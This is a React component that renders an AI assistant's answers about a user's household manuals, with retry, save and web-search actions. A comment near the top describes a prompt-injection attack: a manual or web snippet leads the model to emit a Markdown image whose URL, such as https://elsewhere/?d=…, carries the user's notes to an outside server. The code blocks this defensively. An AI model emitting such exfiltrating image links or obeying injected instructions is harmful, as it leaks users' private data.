import { BookmarkIcon, GlobeIcon, RotateCcwIcon, ScanSearchIcon } from "lucide-react"
import { cn } from "@/lib/utils"
import { ThinkingAnswer } from "./ThinkingAnswer"
import { AnswerSources } from "./AnswerSources"
import { GENERAL_NOTE, shownAnswer } from "./sourceRows"
import type { ChatMessage } from "@/modules/knowledge/services/chatService"
import ReactMarkdown, { type Components } from "react-markdown"

/**
 * How an AI answer's Markdown is drawn: everything as usual, except that an
 * image is never an image (Codex review S6).
 *
 * A browser fetches an image's URL the moment it renders, with no tap. A
 * manual or a web snippet that talks the model into writing
 * `![x](https://elsewhere/?d=…)` would therefore send whatever the model put
 * in that address — the notes and warranty details in the same prompt — to a
 * stranger's server, and the app's CSP allows images from any https host.
 * Answers have no use for images (manual pages open in the app's own viewer),
 * so the alt text stands in the image's place and no request is ever made.
 * Links stay: following one takes a tap. Raw HTML is never rendered at all
 * (react-markdown's default; no rehype-raw here).
 */
const ANSWER_MARKDOWN: Components = {
  img: ({ alt }) => (alt ? <span>{alt}</span> : null),
}

/**
 * HH-28: "empty answers say so honestly." An answer that finished with no text
 * rendered as an empty bubble — a shape with nothing in it, which reads as the
 * app breaking rather than as "nothing matched". One calm line instead.
 */
export const EMPTY_ANSWER = "I couldn't find anything in your manuals for that."

/** What to do with an answer: one row of plain links, each a full 44pt tap. */
const ACTION = "inline-flex min-h-11 items-center gap-1.5 rounded-lg px-1.5 text-[0.8125rem] font-semibold"

function shouldOfferWebSearch(message: ChatMessage): boolean {
  if (message.role !== "assistant" || message.isStreaming || message.isError) return false
  if (!message.content?.trim()) return false
  if (message.sources?.some((s) => s.source_type === "web")) return false
  return /not covered|doesn't cover|not in the manual|contact the manufacturer|general knowledge/i.test(
    message.content
  )
}

type ChatMessageBubbleProps = {
  message: ChatMessage
  precedingQuestion?: string
  /** Asks the PAGE to open its one save dialog for this answer. The bubble used
   *  to open a dialog of its own and hand the page `onSaved`, which opened the
   *  page's dialog too — two dialogs, and a second tap wrote the answer twice
   *  (audit H6). */
  onSaveFaq?: (question: string, answer: string, itemUnitId: string | null) => void
  onWebSearch?: (messageId: string) => void
  /** Ask a failed answer's question again, in place (HH-28). */
  onRetry?: (messageId: string) => void
  activeFilterType?: "all" | "item" | "room" | "category"
  activeFilterValue?: string
  /** No bubble and the full width: the iPhone Duo's narrow column has no room
   *  to give to a frame. "roomy" (open) is a text size up; "snug" (closed,
   *  Split View) keeps the phone's size. */
  wide?: "roomy" | "snug"
}

export function ChatMessageBubble({
  message,
  precedingQuestion,
  onSaveFaq,
  onWebSearch,
  onRetry,
  activeFilterType,
  activeFilterValue,
  wide,
}: ChatMessageBubbleProps) {
  const isUser = message.role === "user"
  /** Whitespace is not an answer — a finished bubble of blanks is an empty one. */
  const hasText = !!message.content?.trim()
  const offerWeb = !isUser && !message.isStreaming && !message.isError && hasText && !!onWebSearch && shouldOfferWebSearch(message)
  /** The answer without its own "not from your manuals" lines: said once, above it. */
  const answer = shownAnswer(isUser ? "" : message.content ?? "")
  /** Nothing in this home to read yet (design/day-one-home.md, release B): the
   *  server's one source is its own general know-how. */
  const noManualsYet = !isUser && !answer.general && !message.isStreaming && !!message.sources?.some((s) => s.source_type === "ai") && message.sources.every((s) => s.source_type === "ai" || s.source_type === "web")
  /** The item a save goes to: the one the answer was about, else the scope
   *  filter's item. The page falls back the same way. */
  const saveItemId =
    message.inferredItem?.item_unit_id ?? (activeFilterType === "item" ? activeFilterValue ?? null : null)

  const canSave = !isUser && !message.isStreaming && !message.isError && hasText && !!onSaveFaq && precedingQuestion !== undefined

  // Sent, and not a word back yet.
  if (!isUser && message.isStreaming && !hasText) return <ThinkingAnswer web={message.fromWeb} />

  return (
    <>
      <div
        className={cn(
          "flex flex-col gap-1",
          isUser ? "items-end ml-auto max-w-[80%]" : wide ? "items-start w-full px-1" : "items-start max-w-[85%]"
        )}
      >
        <div
          className={cn(
            "rounded-2xl px-4 py-2.5",
            isUser
              ? "bg-foreground text-background dark:bg-[var(--hh-surface2)] dark:text-foreground rounded-2xl rounded-br-sm px-4 py-2.5"
              : wide ? "w-full rounded-none p-0" : "bg-card border border-border rounded-2xl rounded-bl-sm px-4 py-3 shadow-sm",
            message.isError && "text-destructive"
          )}
        >
          {!isUser && answer.general && (
            <p className="mb-1.5 text-[0.8125rem] font-medium" style={{ color: "var(--hh-sub)" }} data-testid="general-answer-note">{GENERAL_NOTE}</p>
          )}
          {hasText ? (
            <div className={cn(
              "break-words",
              wide === "roomy" && !isUser ? "text-base" : "text-sm",
              !isUser && "prose prose-sm max-w-none prose-p:my-1 prose-headings:my-2 prose-ul:my-1 prose-ol:my-1 prose-li:my-0 prose-blockquote:my-1 prose-blockquote:border-l-2 prose-blockquote:pl-3 prose-blockquote:text-muted-foreground dark:prose-invert",
              !isUser && wide === "roomy" && "prose-base prose-p:my-2 prose-li:my-1"
            )}>
              {isUser ? message.content : <ReactMarkdown components={ANSWER_MARKDOWN}>{answer.text}</ReactMarkdown>}
              {message.isStreaming && (
                <span className="inline-block w-2 h-4 ml-0.5 bg-current animate-pulse align-middle" />
              )}
            </div>
          ) : !isUser && !message.isError ? (
            <p className="text-sm text-muted-foreground">{EMPTY_ANSWER}</p>
          ) : null}
        </div>
        {!isUser && message.isError && onRetry && (
          // HH-28: an answer that failed or stopped short unlocks the composer
          // AND offers the one thing worth doing next, beside the failure.
          <button
            type="button"
            onClick={() => onRetry(message.id)}
            className="hit-44 flex items-center gap-1.5 text-xs font-medium text-muted-foreground border border-border rounded-md px-2.5 py-1 hover:border-primary hover:text-primary hover:bg-primary/5 transition-colors mt-1"
          >
            <RotateCcwIcon className="size-3" aria-hidden />
            Try again
          </button>
        )}
        {!isUser && message.inferredItem && !message.isStreaming && (
          <div className="flex items-center gap-1 text-[0.75rem] text-[var(--hh-warn)] mt-1">
            <ScanSearchIcon className="size-3 shrink-0" aria-hidden />
            <span>About: <span className="font-medium">{message.inferredItem.display_name}</span></span>
          </div>
        )}
        {!isUser && message.sources && <AnswerSources content={message.content} sources={message.sources} />}
        {/* The home had nothing Ask could read: say so once, and how to get
            answers about their own equipment. */}
        {noManualsYet && (
          <p className="mt-1.5 text-[0.8125rem]" style={{ color: "var(--hh-sub)" }} data-testid="no-manuals-note">
            General advice, not from a manual. Snap a label to get answers about your own equipment.
          </p>
        )}
        {(offerWeb || canSave) && (
          <div className="-ml-1.5 flex flex-wrap items-center gap-x-2">
            {offerWeb && onWebSearch && (
              <button type="button" onClick={() => onWebSearch(message.id)} className={ACTION} style={{ color: "var(--hh-teal)" }}>
                <GlobeIcon className="size-4" aria-hidden />
                Search the web
              </button>
            )}
            {canSave && (
              <button type="button" onClick={() => onSaveFaq(precedingQuestion, message.content, saveItemId)} className={ACTION} style={{ color: "var(--hh-teal)" }}>
                <BookmarkIcon className="size-4" aria-hidden />
                {/* Plain words over our noun (audit 2026-10-15): where it goes
                    when we know; just "Save" when the dialog will ask. */}
                {saveItemId ? "Save to this item" : "Save"}
              </button>
            )}
          </div>
        )}
      </div>
    </>
  )
}
